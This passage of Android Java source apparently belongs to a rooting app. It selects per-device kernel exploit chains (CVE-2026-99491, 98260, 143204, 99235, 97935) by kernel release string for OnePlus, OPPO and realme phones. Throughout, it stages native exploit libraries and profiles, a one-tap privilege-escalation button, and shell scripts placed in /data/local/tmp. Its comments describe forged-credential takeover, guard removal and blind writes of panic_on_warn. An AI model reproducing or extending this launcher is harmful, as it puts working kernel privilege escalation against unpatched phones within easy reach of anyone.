                    "OnePlus Ace 6T / CPH2841 b1d 6.12.69 · Shizuku 走 shell 链，否则应用内 UMH 链", "uar61821",
                    "uar61821", "profile_b1d_umh_cve143204.json", ""));
        } else if (rel.equals("6.6.118-android15-8-ge10635625ae9-abogki577807702-4k")) {
            out.add(new Option("cve99491-ace6", "CVE-2026-99491",
                    "一加 Ace 6 / GT7 Pro 系列 / Find X8 Ultra 系列 6.6.118 标定 profile", "uhidroot",
                    "profile_ace6_ge10635625ae9.json", "", ""));
        } else if (rel.equals("6.6.66-android15-8-g4dc61d72e02f-abogki415959920-4k")) {
            out.add(new Option("cve99491-findx8s-605", "CVE-2026-99491",
                    "OPPO Find X8s+ 15.0.1.605 / 一加 13 15.0.0.851 标定 profile", "uhidroot",
                    "profile_plb110_g4dc61d72e02f.json", "", ""));
        } else if (rel.equals("6.6.82-android15-8-o-g3b30dff93dd7-4k")) {
            out.add(new Option("cve99491-rmx3687", "CVE-2026-99491",
                    "realme 10 Pro+ (RMX3687) 15.0.0.1630 标定 profile", "uhidroot",
                    "profile_rmx3687_g3b30dff93dd7.json", "", ""));
        } else if (rel.equals("6.6.118-android15-8-g9bc34d5b0c79-abogki537459655-4k")) {
            out.add(new Option("cve99491-13t-ace6", "CVE-2026-99491",
                    "realme GT7 Pro 竞速版 / 一加 13T / 一加 Ace6 / 一加 Turbo 6 / OPPO Reno14 Pro 17.0.1.200 标定 profile", "uhidroot",
                    "profile_op13t_g9bc34d5b0c79.json", "", ""));
            out.add(new Option("cve143204-rmx5090", "CVE-2026-143204 (实验)",
                    "realme GT7 Pro 竞速版 / 6.6.118 g9bc34d5b0c79 · 应用内 UMH 链", "uar61821",
                    "uar61821", "profile_rmx5090_g9bc34d5b0c79_cve143204.json", ""));
        } else if (rel.equals("6.6.118-android15-8-gb1422e39c313-abogki552867473-4k")) {
            out.add(new Option("cve99491-ace6-200", "CVE-2026-99491",
                    "一加 Ace6 / 13T / OPPO Reno14 Pro 17.0.1.200 标定 profile", "uhidroot",
                    "profile_op13t_gb1422e39c313.json", "", ""));
        } else if (rel.equals("6.6.118-android15-8-g93e223c276e7-abogki500782043-4k")) {
            out.add(new Option("cve99491-op13-501", "CVE-2026-99491",
                    "一加 13 / 13T / Ace 6 16.0.9.400~10.500 / Find X8 Ultra 16.0.9.401 标定 profile", "uhidroot",
                    "profile_op13_g93e223c276e7.json", "", ""));
        } else if (rel.equals("6.6.30-android15-8-g013ec21bba94-abogki383916444-4k")) {
            out.add(new Option("cve99491-gt7pro-510", "CVE-2026-99491",
                    "realme GT7 Pro 15.0.0.510 标定 profile", "uhidroot",
                    "profile_gt7pro_g013ec21bba94.json", "", ""));
        } else if (rel.equals("6.6.30-android15-8-g03734e3049cb-ab12479134-4k")) {
            out.add(new Option("cve99491-pkb110-832", "CVE-2026-99491",
                    "OPPO Find X8 (PKB110) 15.0.0.832 标定 profile", "uhidroot",
                    "profile_pkb110_g03734e3049cb_99491.json", "", ""));
        } else if (rel.equals("6.6.30-android15-8-gc6f5283046c6-ab12364222-4k")) {
            out.add(new Option("cve99491-pkb110", "CVE-2026-99491",
                    "OPPO Find X8 (PKB110) 15.0.0.204 标定 profile", "uhidroot",
                    "profile_pkb110_gc6f5283046c6.json", "", ""));
            out.add(new Option("cve143204-pkb110", "CVE-2026-143204 (实验)",
                    "OPPO Find X8 (PKB110) 15.0.0.204 · 应用内 UMH 链", "uar61821",
                    "uar61821", "profile_pkb110_gc6f5283046c6_cve143204.json", ""));
        } else if (rel.equals("6.1.157-android14-11-o-gb97151f644be")) {
        } else if (rel.equals("6.1.75-android14-11-o-gdbbbe9ebaaa8")) {
        } else if (rel.equals("6.1.118-android14-11-o-gfc5804d837ba")) {
        } else if (rel.equals("6.1.134-android14-11-o-ge00e8c16c614")) {
        } else if (rel.equals("6.1.57-android14-11-o-gc85bab029513")) {
        } else if (rel.equals("6.1.157-android14-11-o-gdc612721d560")) {
        } else if (rel.equals("5.15.197-android13-8-o-01214-gbee5b6ef6244")) {
            out.add(new Option("cve99491-gt5-150w", "CVE-2026-99491",
                    "realme GT5 150W 16.0.5.1300 标定 profile", "uhidroot",
                    "profile_gt5_150w_gbee5b6ef6244.json", "", ""));
        } else if (rel.equals("5.15.197-android13-8-o-01215-gebb3f44fc108")) {
            out.add(new Option("cve99491-findx6pro-1301", "CVE-2026-99491",
                    "OPPO Find X6 Pro 16.0.5.1301 标定 profile", "uhidroot",
                    "profile_findx6pro_gebb3f44fc108.json", "", ""));
            out.add(new Option("cve99235-findx6pro", "CVE-2026-99235 (实验)",
                    "OPPO Find X6 Pro 16.0.5.1301 · 5.15.197 99235 8字节写", "cve99235_515",
                    "ek99235_515", "profile_findx6pro_99235_515.profile",
                    "kernelsu-332-515.ko"));
        } else if (rel.equals("6.1.157-android14-11-o-g51751622ada0")) {
        } else if (rel.equals("6.1.141-android14-11-o-gffc54a6d2287")) {
        } else if (rel.equals("6.1.157-android14-11-o-gfa18a61ca1b1")) {
        } else if (rel.equals("6.1.157-android14-11-o-g80a775ace889")) {
        } else if (rel.equals("6.1.172-android14-11-o-gf87ad508a2ff")) {
        } else if (rel.equals("6.1.172-android14-11-o-gda8dce8b8555")) {
        } else if (rel.equals("6.1.157-android14-11-o-g7335883bfebb")) {
        } else if (rel.equals("6.1.157-android14-11-o-g3d5d51510424")) {
        } else if (rel.equals("6.1.157-android14-11-o-g5f64f501685f")) {
        } else if (rel.equals("6.1.157-android14-11-o-g9cea0a157758")) {
        } else if (rel.equals("6.1.157-android14-11-o-g8d67660c4543")) {
        } else if (rel.equals("6.1.157-android14-11-o-g7aec5f0fcc25")) {
        } else if (rel.equals("6.1.157-android14-11-o-gdb34703cc893")) {
        } else if (rel.equals("6.1.157-android14-11-o-ga05da223fb30")) {
        } else if (rel.equals("6.1.157-android14-11-o-gc2dad16af736")) {
        } else if (rel.equals("6.12.69-android16-6-g242e1a07f878-ab15865446-4k")) {
            out.add(new Option("cve99491-gt8pro", "CVE-2026-99491",
                    "GT8 Pro 6.12.69 标定 profile", "uhidroot",
                    "profile_gt8pro_g242e1a07f878.json", "", ""));
        } else if (rel.equals("6.6.118-android15-8-gec30016c2cfd-abogki573470180-4k")) {
            out.add(new Option("cve99491-ec300", "CVE-2026-99491",
                    "Find X10 E / Reno17 Pro / Find X8s 系列 / 真我 GT7 / OPPO Reno16 / Reno16 Pro / K15 Pro+ 6.6.118 标定 profile", "uhidroot",
                    "profile_ec300_gec30016c2cfd.json", "", ""));
            out.add(new Option("cve143204-reno16pro", "CVE-2026-143204 (实验)",
                    "OPPO Reno16 Pro / 6.6.118 ec30016c2cfd · 应用内 UMH 链", "uar61821",
                    "uar61821", "profile_reno16pro_ec30016c2cfd_cve143204.json", ""));
        } else if (rel.equals("6.6.118-android15-8-gcfe96e1b603c-ab16683816-4k")) {
            out.add(new Option("cve99491-findn5", "CVE-2026-99491",
                    "Find N5 6.6.118 标定 profile", "uhidroot",
                    "profile_findn5_gcfe96.json", "", ""));
        } else if (rel.equals("6.18.21-android17-5-o-gc3fe2bc1b709-4k")) {
            out.add(new Option("cve99491-realme-v70", "CVE-2026-99491",
                    "", "shark",
                    "libkozchain.so", "chain", ""));
            out.add(new Option("cve143204-v70", "CVE-2026-143204 (实验)",
                    "realme V70 17.0.1.100 · UMH 测试链", "uar61821",
                    "uar61821", "profile_v70_gc3fe2bc1b709_cve143204.json", ""));
            out.add(new Option("cve99235-v70", "CVE-2026-99235 (实验)",
                    "realme V70 17.0.1.100 · 99491 slide + 99235 8字节写", "cve99235",
                    "libcve99235_v70.so", "libk61821r.so",
                    "profile_realme_v70_gc3fe2bc1b709.json"));
        } else if (rel.equals("6.18.21-android17-5-g7fcbffcad3e1-ab16353812-4k")
                || rel.equals("6.18.21-android17-5-g5489049a8442-ab16881216-4k")
                || rel.equals("6.18.21-android17-5-gf957accaf563-ab15926176-4k")) {
            out.add(new Option("cve99491-61821", "CVE-2026-99491",
                    "", "shark",
                    "libkozchain.so", "chain", ""));
            out.add(new Option("cve143204-pyb110", "CVE-2026-143204 (实验)",
                    "OnePlus 16 PYB110 · UMH 测试链", "uar61821",
                    "uar61821",
                    rel.contains("gf957accaf563")
                            ? "profile_pyb110_gf957_cve143204.json"
                            : (rel.contains("g7fcbffcad3e1")
                               ? "profile_pyb110_g7fcbff_cve143204.json"
                               : "profile_pyb110_g5489049_cve143204.json"), ""));
            if (rel.contains("g7fcbffcad3e1")) {
                out.add(new Option("cve99235-pyb110", "CVE-2026-99235 (实验)",
                        "OnePlus 16 PYB110 6.18.21 g7fcbff · 99491 slide + 99235 8字节写", "cve99235",
                        "libcve99235.so", "", ""));
            } else if (rel.contains("g5489049")) {
                out.add(new Option("cve99235-g548", "CVE-2026-99235 (实验)",
                        "OnePlus 16 / Find X10 Pro Max 6.18.21 g548 · 99491 slide + 99235 8字节写", "cve99235",
                        "libcve99235_g548.so", "libk61821r.so",
                        "profile_pyb110_g5489049_99491.json"));
            } else {
                out.add(new Option("cve99235-gf957", "CVE-2026-99235 (实验)",
                        "OnePlus 16 PYB110 6.18.21 gf957 · 99491 slide + 99235 8字节写", "cve99235",
                        "libcve99235_gf957.so", "libk61821r.so",
                        "profile_pyb110_gf957_cve99491.json"));
            }
        } else if (rel.equals("6.18.21-android17-5-o-g2e4dc058def9-4k")) {
            out.add(new Option("cve99491-a6x-102", "CVE-2026-99491",
                    "", "shark",
                    "libkozchain.so", "chain", ""));
            out.add(new Option("cve143204-a6x", "CVE-2026-143204 (实验)",
                    "OPPO A6x 5G 17.0.0.102 · UMH 测试链", "uar61821",
                    "uar61821", "profile_plt140_g2e4dc058def9_cve143204.json", ""));
            out.add(new Option("cve99235-a6x", "CVE-2026-99235 (实验)",
                    "OPPO A6x 5G 17.0.0.102 · 99491 slide + 99235 8字节写", "cve99235",
                    "libcve99235_a6x.so", "libk99491real.so",
                    "profile_a6x_g2e4dc_99491.json"));
        } else if (rel.equals("6.18.21-android17-5-o-g22682f37bda8-4k")) {
            out.add(new Option("cve99491-pls120-100", "CVE-2026-99491",
                    "", "shark",
                    "libkozchain.so", "chain", ""));
            out.add(new Option("cve143204-pls120", "CVE-2026-143204 (实验)",
                    "OPPO A6 5G (PLS120) 17.0.0.100 · UMH 测试链", "uar61821",
                    "uar61821", "profile_pls120_g22682f37bda8_cve143204.json", ""));
            out.add(new Option("cve99235-pls120", "CVE-2026-99235 (实验)",
                    "OPPO A6 5G (PLS120) 17.0.0.100 · 99491 slide + 99235 8字节写", "cve99235",
                    "libcve99235_pls120.so", "libk99491real.so",
                    "profile_pls120_g22682f37bda8.json"));
        } else {
            out.add(unavailable99491());
        }

        /* ---- CVE-2026-98260 ---- */
        if (rel.equals("6.6.118-android15-8-g9bc34d5b0c79-abogki537459655-4k")
                || rel.equals("6.6.118-android15-8-gb1422e39c313-abogki552867473-4k")) {
            out.add(timer("timer98260-13t", "Timer 独立实现 · realme GT7 Pro 竞速版 / 一加13T / 一加 Ace6 / 一加 Turbo 6 / OPPO Reno14 Pro 17.0.1.200 profile"));
            out.add(shark("shark98260-13t", "Shark-en 6.6.118 原生链", row));
        } else if (rel.equals("6.6.118-android15-8-gc4127a25dcf3-ab15863337-4k")) {
            out.add(shark("shark98260-pad2pro", "Shark-en 6.6.118 原生链", row));
            out.add(timer("timer98260-pad2pro", "Timer 独立实现 · 一加平板2 Pro 16.0.10.600 profile"));
        } else if (rel.equals("6.12.58-android16-6-o-g96c5b8ea00fb-4k")) {
            out.add(timer("timer98260-reno12",
                    "Timer 独立实现 · OPPO Reno12 16.0.5.1300 profile"));
        } else if (rel.equals("6.12.58-android16-6-g7704a1ae279b-ab15213644-4k")) {
            out.add(shark("shark98260-ace6ult", "Shark-en 6.12.58 原生链", row));
            out.add(timer("timer98260-ace6ult", "Timer 独立实现 · 一加 Ace6 至尊版 16.0.10.500 profile"));
        } else if (rel.equals("6.1.75-android14-11-o-gdbbbe9ebaaa8")) {
            out.add(timerpf("timer98260-opd2404",
                    "Timer 独立实现 · 一加平板 Pro (OPD2404) 14.1.0.602(CN01) profile"));
        } else if (rel.equals("6.1.118-android14-11-o-gfc5804d837ba")) {
            out.add(timerpf("timer98260-cph2573",
                    "Timer 独立实现 · OnePlus 12 (CPH2573) 16.0.2.400(EX01) profile"));
        } else if (rel.equals("6.1.134-android14-11-o-ge00e8c16c614")) {
            out.add(timerpf("timer98260-ace5-speed", "Timer 独立实现 · 一加 Ace 5 竞速版 16.0.5.701 profile"));
        } else if (rel.equals("6.1.57-android14-11-o-gc85bab029513")) {
            out.add(timerpf("timer98260-gt6", "Timer 独立实现 · 真我 GT6 14.1.0.110 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-gdc612721d560")) {
            out.add(timerpf("timer98260-ace5-pkg110", "Timer 独立实现 · 一加 Ace 5（PKG110）17.0.1.200 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-g51751622ada0")) {
            out.add(timerpf("timer98260-pkp110",
                    "Timer 独立实现 · OPPO A5 Pro 5G (PKP110) 16.0.5.1301 profile"));
        } else if (rel.equals("6.1.141-android14-11-o-gffc54a6d2287")) {
            out.add(timerpf("timer98260-ace3pro-141",
                    "Timer 独立实现 · 一加 Ace 3 Pro 16.0.5.1001 · 6.1.141 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-gfa18a61ca1b1")) {
            out.add(timerpf("timer98260-ace3pro", "Timer 独立实现 · Ace 3 Pro / Ace 3V / GT Neo6 系列 6.1 profile"));
        } else if (rel.equals("6.1.172-android14-11-o-gf87ad508a2ff")) {
            out.add(timerpf("timer98260-reno13", "Timer 独立实现 · OPPO Reno13 / Reno13 Pro / Pad3 / 一加平板 6.1 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-gdb34703cc893")) {
            out.add(timerpf("timer98260-gt5pro", "Timer 独立实现 · realme GT5 Pro 6.1 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-ga05da223fb30")) {
            out.add(timerpf("timer98260-ace5race", "Timer 独立实现 · 一加 Ace5 竞速版 17.0.x.101 profile"));
        } else if (rel.equals("6.1.172-android14-11-o-gda8dce8b8555")) {
            out.add(timerpf("timer98260-x7", "Timer 独立实现 · OPPO Find X7 17.0.2.301 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-g7335883bfebb")) {
            out.add(timerpf("timer98260-neo7", "Timer 独立实现 · realme Neo7 17.0.0.105 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-g80a775ace889")) {
            out.add(timerpf("timer98260-pad3",
                    "Timer 独立实现 · OPPO Pad 3 (OPD2405) 16.0.5.1301 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-g3d5d51510424")) {
            out.add(timerpf("timer98260-op12",
                    "Timer 独立实现 · OnePlus 12 (CPH2573) 17.0.0.100 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-g5f64f501685f")) {
            out.add(timerpf("timer98260-turbo6v",
                    "Timer 独立实现 · OnePlus Turbo 6V 17.0.0.101 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-g9cea0a157758")) {
            out.add(timerpf("timer98260-op12-300",
                    "Timer 独立实现 · OnePlus 12 17.0.2.300 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-g8d67660c4543")) {
            out.add(timerpf("timer98260-op12-300-eu",
                    "Timer 独立实现 · OnePlus 12 EU 17.0.2.300 profile"));
        } else if (rel.equals("6.1.172-android14-11-o-gf0e9dec45b4f")) {
            out.add(juzi97935("cve97935-reno14",
                    "tracefs hist 命名触发器 UAF · OPPO Reno14 (PLA110) 17.0.1.200 profile",
                    "profile_reno14_97935.profile"));
        } else if (rel.equals("6.1.157-android14-11-o-g9f3e0d04f8d6")) {
            /* PYS110 改走 GhostKey 同链：fake cred 接管（不卸 guard / 不做 capfirst），
             * 任何 plant 之前先盲写 panic_on_warn=0（profile 的 panic_first=1）。 */
            out.add(timer("timer98260-turbo6x",
                    "GhostKey 同链 · fake cred 接管 + panic_first 盲写 · OnePlus Turbo 6X (PYS110) 16.0.5.1308 profile"));
            out.add(juzi97935("cve97935-turbo6x",
                    "实验性 · tracefs hist 命名触发器 UAF · OnePlus Turbo 6X (PYS110) 16.0.5.1308 profile",
                    "profile_turbo6x_97935.profile"));
            /* CVE-2026-99491（WACOM UHID 链）。这个内核没有官方标定档：用 6.1 家族模板
             * + 本内核派生的逐 build 字段（8 个符号地址、cred_site_low21）生成，
             * 已过 uhidroot 自带的 validate（0 problem）。未真机验证，仅测试。 */
            out.add(new Option("cve99491-pys110", "CVE-2026-99491 (实验)",
                    "WACOM UHID 链 · OnePlus Turbo 6X (PYS110) 16.0.5.1308 标定中（未验证）",
                    "uhidroot", "profile_pys110_g9f3e0d_99491.json", "", ""));
        } else if (rel.equals("5.15.197-android13-8-o-01214-gbee5b6ef6244")) {
            out.add(timer("timer98260-gt5-150w", "Timer 独立实现 · realme GT5 150W 16.0.5.1300 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-gc2dad16af736")) {
            out.add(new Option("timer98260-ace5race-501", "CVE-2026-98260 · Timer",
                    "一加 Ace 5 竞速版 16.0.10.501 · capfirst（卸 guard → 写 uid → ksud late-load 接 KernelSU）",
                    "timerpf", "", "", ""));
        } else if (rel.equals("6.1.145-android14-11-g02f12e7bde97")) {
            out.add(timerpf("timer98260-vivoy500", "Timer 独立实现 · vivo Y500 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-gb97151f644be")) {
            /* 以前因为 fake_cred plant 的 WARN 在 panic_on_warn=1 时 panic 而隐藏；
             * capfirst 在 mode-2 plant 之前就先清 panic_on_warn，可以开了。 */
            out.add(timerpf("timer98260-gtneo6-1310", "Timer 独立实现 · realme GT Neo6 16.0.5.1310 profile"));
        } else if (rel.equals("6.6.66-android15-8-g4dc61d72e02f-abogki415959920-4k")) {
            out.add(timer("timer98260-findx8s-605", "Timer 独立实现 · OPPO Find X8s+ 15.0.1.605 / 一加 13 15.0.0.851 profile"));
        } else if (rel.equals("6.6.82-android15-8-o-g3b30dff93dd7-4k")) {
            out.add(timer("timer98260-rmx3687", "Timer 独立实现 · realme 10 Pro+ (RMX3687) 15.0.0.1630 profile"));
        } else if (rel.equals("6.12.69-android16-6-g242e1a07f878-ab15865446-4k")) {
            out.add(shark("shark98260-g242", "Shark-en 6.12.69 原生链", row));
            out.add(timer("timer98260-g242", "Timer 独立实现 · GT8 Pro profile"));
        } else if (rel.equals("6.6.118-android15-8-ge10635625ae9-abogki577807702-4k")) {
            out.add(timer("timer98260-ace6", "Timer 独立实现 · Ace 6 / GT7 Pro 系列 / Find X8 Ultra 系列 profile"));
        } else if (rel.equals("6.6.118-android15-8-g93e223c276e7-abogki500782043-4k")) {
            out.add(timer("timer98260-op13-501", "Timer 独立实现 · 一加 13 / 13T / Ace 6 16.0.9.400~10.500 / Find X8 Ultra 16.0.9.401 profile"));
        } else if (rel.equals("6.6.89-android15-8-ge6068c2aa11d-abogki454747580-4k")) {
            out.add(timer("timer98260-k13turbo-501", "Timer 独立实现 · OPPO K13 Turbo 16.0.3.501 profile"));
        } else if (rel.equals("6.6.89-android15-8-gf4dc45704e54-abogki446052083-4k")) {
            out.add(timer("timer98260-op13t-501", "Timer 独立实现 · 一加 13T 16.0.3.501/502 profile"));
        } else if (rel.equals("6.6.89-android15-8-g7e1f3c083cc6-abogki467167594-4k")) {
            out.add(timer("timer98260-op13t-701", "Timer 独立实现 · 一加 13T 16.0.5.701/7.200/8.300 profile"));
        } else if (rel.equals("6.6.118-android15-8-g443a198f58bf-ab16467009-4k")) {
            out.add(timer("timer98260-findx8-300", "Timer 独立实现 · OPPO Find X8 / X8 Pro 17.0.2.300/301 profile"));
        } else if (rel.equals("5.15.197-android13-8-o-01222-g5db9a745ae6b")) {
            out.add(timer("timer98260-findx6pro-701", "Timer 独立实现 · OPPO Find X6 Pro / OnePlus 11 17.0.1.200/201 profile"));
        } else if (rel.equals("5.15.197-android13-8-o-ge6333e77a9d9")) {
            out.add(timer("timer98260-findx6-701", "Timer 独立实现 · OPPO Find X6 17.0.1.200 profile"));
        } else if (rel.equals("5.15.197-android13-8-o-01215-gebb3f44fc108")) {
            out.add(timer("timer98260-findx6pro-1301", "Timer 独立实现 · OPPO Find X6 Pro 16.0.5.1301 profile"));
        } else if (rel.equals("5.15.197-android13-8-o-01328-g85a48af44353")) {
            out.add(timer("timer98260-pll110", "Timer 独立实现 · OPPO K13s 5G (PLL110) 16.0.5.1301 profile"));
        } else if (rel.equals("6.6.118-android15-8-g0908354dac1b-ab16143355-4k")) {
            out.add(timer("timer98260-k90u",
                    "Timer 独立实现 · Redmi K90 Ultra (6.6.118 g0908354dac1b) profile"));
        } else if (rel.equals("5.15.197-android13-8-o-g00d4e8e246c3")) {
            out.add(timer("timer98260-515197",
                    "Timer 独立实现 · 5.15.197 g00d4e8e246c3 profile"));
        } else if (rel.equals("6.12.38-android16-5-g844001fb8721-ab14552068-4k")) {
            out.add(shark("shark98260-g844", "Shark-en 原生引擎", row));
            out.add(timer("timer98260-g844",
                    "Timer 独立实现 · OnePlus Ace 6T (6.12.38 g844001fb8721) profile"));
        } else if (rel.equals("6.6.30-android15-8-g013ec21bba94-abogki383916444-4k")) {
            out.add(timer("timer98260-gt7pro-510", "Timer 独立实现 · realme GT7 Pro 15.0.0.510 profile"));
            out.add(shark("shark98260-ace6", "Shark-en 6.6.118 原生链（Ace 6 / GT7 Pro 系列 / Find X8 Ultra 系列）", row));
        } else if (rel.equals("6.6.30-android15-8-g03734e3049cb-ab12479134-4k")) {
            out.add(timer("timer98260-pkb110-832",
                    "Timer 独立实现 · OPPO Find X8 (PKB110) 15.0.0.832 profile"));
        } else if (rel.equals("6.6.30-android15-8-gc6f5283046c6-ab12364222-4k")) {
            out.add(timer("timer98260-pkb110",
                    "Timer 独立实现 · OPPO Find X8 (PKB110) 15.0.0.204 profile"));
        } else if (rel.equals("6.6.118-android15-8-gcfe96e1b603c-ab16683816-4k")) {
            out.add(timer("timer98260-findn5", "Timer 独立实现 · Find N5 profile"));
        } else if (rel.equals("6.6.118-android15-8-gec30016c2cfd-abogki573470180-4k")) {
            out.add(timer("timer98260-ec300", "Timer 独立实现 · Find X10 E / Reno17 Pro / Find X8s 系列 / 真我 GT7 / OPPO Reno16 / Reno16 Pro / K15 Pro+ profile"));
        } else if (rel.equals("6.12.69-android16-6-g5fd39602326e-ab16372235-4k")) {
            out.add(timer("timer98260-g5fd",
                    "Timer 独立实现 · Find X9 Pro 301 / OnePlus Turbo 7 306 g5fd profile"));
        } else if (rel.equals("6.12.69-android16-6-gb1d12d482d76-ab16966461-4k")) {
            boolean pmb110 = Build.MODEL.contains("PMB110") || Build.MODEL.contains("OP64D7L1");
            if (!pmb110) {
                // Shark K61269 is verified on CPH2841/PMA110 but its fake-cred
                // stage is unstable on PMB110 post-OTA builds; keep it for
                // the original devices only.
                out.add(new Option("shark98260-gb1d", "CVE-2026-98260 · Shark",
                        "Shark-en 6.12.69 原生链", "shark",
                        "libk61269.so", "run", ""));
            }
            out.add(timer("timer98260-gb1d",
                    "Timer 独立实现 · CPH2841 gb1d profile"));
        } else if (rel.equals("6.18.21-android17-5-o-gc3fe2bc1b709-4k")) {
            out.add(timer("timer98260-realme-v70", "Timer 独立实现 · realme V70 17.0.1.100 profile"));
        } else if (rel.equals("6.18.21-android17-5-g5489049a8442-ab16881216-4k")) {
            out.add(timer("timer98260-g548", "Timer 独立实现 · OnePlus 16 / Find X10 Pro Max 17.0.2.301/302 profile"));
        } else if (rel.equals("6.18.21-android17-5-gf957accaf563-ab15926176-4k")) {
            out.add(timer("timer98260-gf957", "Timer 独立实现 · OnePlus 16 PYB110 17.0.0.157 profile"));
            out.add(shark("shark98260-pyb110-gf957", "Shark-en 6.18.21 原生链", row));
        } else if (rel.equals("6.18.21-android17-5-g7fcbffcad3e1-ab16353812-4k")) {
            out.add(timer("timer98260-g7fcbff", "Timer 独立实现 · OnePlus 16 PYB110 17.0.1.201 profile"));
            out.add(shark("shark98260-pyb110-g7fcbff", "Shark-en 6.18.21 原生链", row));
        } else if (rel.equals("6.18.21-android17-5-o-g2e4dc058def9-4k")) {
            /* Timer is hidden for A6x: its first fake_cred plant hits a WARN
             * and reboots on this vendor kernel. Only 99491 is offered. */
        } else if (rel.equals("6.18.21-android17-5-o-g22682f37bda8-4k")) {
            out.add(timer("timer98260-pls120-100", "Timer 独立实现 · OPPO A6 5G (PLS120) 17.0.0.100 profile"));
        } else if (rel.equals("6.12.23-android16-5-gb2a876903b49-ab14541642-4k")) {
            out.add(timer("timer98260-gt8pro-501", "Timer 独立实现 · realme GT8 Pro 501 / 一加 15 16.0.10.502 profile"));
        } else if (rel.equals("6.12.23-android16-5-g188c695beb6d-ab14367805-4k")) {
            out.add(timer("timer98260-op15-701", "Timer 独立实现 · 一加 15 16.0.5.701 profile"));
        } else if (rel.equals("6.1.157-android14-11-o-g7aec5f0fcc25")) {
            out.add(timerpf("timer98260-x7u", "Timer 独立实现 · OPPO Find X7 Ultra / 卫星通信版 17.0.2.300 profile"));
            out.add(shark("shark98260-x7u", "Shark-en 6.1.157 原生链", row));
        } else {
            out.add(shark("shark98260-" + row[1], "Shark-en 原生引擎", row));
        }
        /* 实验性选项排到最后：自动切换按列表顺序轮转，别一上来就撞实验链。 */
        {
            List<Option> ordered = new ArrayList<Option>();

            for (int i = 0; i < out.size(); i++)
                if (!out.get(i).title.contains("实验")) ordered.add(out.get(i));
            for (int i = 0; i < out.size(); i++)
                if (out.get(i).title.contains("实验")) ordered.add(out.get(i));
            return ordered;
        }
    }

    private boolean launchManagerByShell(String pkg, String[] env) {
        try {
            String comp = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "cmd package resolve-activity --brief -a android.intent.action.MAIN "
                    + "-c android.intent.category.LAUNCHER -p " + pkg + " | tail -n 1"},
                    env, "/").replace("\r", "").trim();
            String out;
            if (comp.contains("/")) {
                out = Shz.exec(new String[]{"/system/bin/sh", "-c",
                        "am start --user 0 -n " + comp + " 2>&1"}, env, "/");
                append("[*] Shell 启动管理器: " + out.trim());
                return !out.contains("Error") && !out.contains("Exception");
            }
            out = Shz.exec(new String[]{"/system/bin/sh", "-c",
                    "monkey -p " + pkg + " -c android.intent.category.LAUNCHER 1 2>&1"},
                    env, "/");
            append("[*] Monkey 启动管理器: " + out.trim());
            return out.contains("Events injected: 1");
        } catch (Throwable t) {
            append("[!] Shell 启动管理器失败: " + t);
            return false;
        }
    }

    private void refreshExploitUi() {
        if (exploitRow == null) return;
        exploitRow.removeAllViews();
        if (options.isEmpty()) {
            exploitHint.setText("当前内核没有可用漏洞");
            return;
        }
        if (selectedOption >= options.size()) selectedOption = 0;
        for (int i = 0; i < options.size(); i++) {
            final int idx = i;
            final Option opt = options.get(i);
            boolean sel = (i == selectedOption);
            TextView chip = new TextView(this);
            chip.setText(opt.title + "\n" + opt.desc
                    + (opt.available ? "" : "  · 当前内核未收录"));
            chip.setTextSize(10.5f);
            chip.setGravity(Gravity.START | Gravity.CENTER_VERTICAL);
            chip.setIncludeFontPadding(false);
            chip.setLineSpacing(dp(2), 1f);
            chip.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
            chip.setPadding(dp(12), dp(10), dp(12), dp(10));
            chip.setTextColor(!opt.available ? 0xFF6F8AA3
                    : (sel ? ACCENT : 0xFFC9DDEB));
            chip.setBackground(sel
                    ? roundedStroke(0xFF123347, 12, ACCENT)
                    : roundedStroke(0xFF15293B, 12, 0xFF27465E));
            chip.setOnClickListener(new View.OnClickListener() {
                @Override public void onClick(View v) {
                    if (running) return;
                    selectedOption = idx;
                    refreshExploitUi();
                }
            });
            LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT);
            if (i > 0) lp.topMargin = dp(8);
            exploitRow.addView(chip, lp);
        }
        Option opt = options.get(selectedOption);
        if (runBtn != null) {
            runBtn.setText("cve98432".equals(opt.kind) ? "开始 98432 测试" : "一键提权");
        }
        exploitHint.setText(opt.available
                ? "当前选择：" + opt.title
                        + (opt.desc == null || opt.desc.length() == 0 ? "" : " · " + opt.desc)
                : "当前选择：" + opt.title + " 暂无当前内核 profile，请切换另一项");
    }

    private String readBootId() {
        FileInputStream in = null;
        try {
            in = new FileInputStream("/proc/sys/kernel/random/boot_id");
            byte[] b = new byte[80];
            int n = in.read(b);
            if (n <= 0) return "";
            return new String(b, 0, n).trim();
        } catch (Throwable t) {
            return "";
        } finally {
            try { if (in != null) in.close(); } catch (Throwable ignored) {}
        }
    }

    private File copyAsset(String name, File dst) throws Exception {
        File parent = dst.getParentFile();
        if (parent != null && !parent.exists()) parent.mkdirs();
        InputStream in = getAssets().open(name);
        OutputStream out = new FileOutputStream(dst);
        try {
            byte[] buf = new byte[65536];
            int n;
            while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
        } finally {
            out.close();
            in.close();
        }
        return dst;
    }

    private String runUhidroot(String[] baseEnv, String profileAsset) throws Exception {
        File dir = new File(getExternalFilesDir(null), "uhidroot");
        if (!dir.exists() && !dir.mkdirs()) throw new Exception("mkdir " + dir);
        copyAsset("uhidroot_tool", new File(dir, "tool"));
        copyAsset("late-load.sh", new File(dir, "late-load.sh"));
        if (profileAsset.startsWith("/")) {
            /* 导入生成的 99491 profile（在 App files 里，不是 asset） */
            copyLocal(new File(profileAsset), new File(dir, "profile.json"));
        } else {
            copyAsset(profileAsset, new File(dir, "profile.json"));
        }
        String work = "/data/local/tmp/cve99491_findn5";
        String logPath = "/data/local/tmp/cve99491_run.log";
        File runSh = new File(dir, "run.sh");
        String runText = "#!/system/bin/sh\n"
                + "cd " + work + " || exit 1\n"
